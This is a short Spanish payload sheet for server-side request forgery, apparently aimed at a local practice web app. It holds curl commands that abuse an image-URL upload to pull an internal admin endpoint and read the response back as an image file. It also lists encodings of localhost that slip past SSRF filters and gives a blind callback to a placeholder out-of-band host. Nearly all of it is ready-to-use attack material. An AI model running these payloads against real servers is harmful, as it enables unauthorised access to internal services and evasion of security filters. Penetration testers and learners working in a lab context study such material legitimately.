# Payloads — ssrf

```bash
BASE=http://localhost:3000
curl -s -o /dev/null -w '%{http_code}\n' "$BASE/profile/image/url" \
  -H "Cookie: token=$TA" --data-urlencode "imageUrl=http://localhost:3000/rest/admin/application-version"
# extensión no reconocida → se guarda como <id>.jpg
curl -s "$BASE/assets/public/images/uploads/$ID_A.jpg"
```
**Éxito:** el "jpg" contiene el JSON de versión. Dentro del contenedor
`localhost:3000` es la propia app, así que no se sale del alcance.

## Evasión de filtros (mismo destino, solo si hay filtro)
| Forma | Valor |
|---|---|
| IPv4 | `http://127.0.0.1:3000/` |
| Corta | `http://127.1:3000/` |
| Decimal | `http://2130706433:3000/` |
| IPv6 | `http://[::1]:3000/` |
| Userinfo | `http://permitido.example@localhost:3000/` |

OOB ciego: `http://OOB_HOST/ssrf-<slug>` (placeholder; no lo inventes).

Fuentes: PortSwigger SSRF, PayloadsAllTheThings (Server Side Request Forgery).
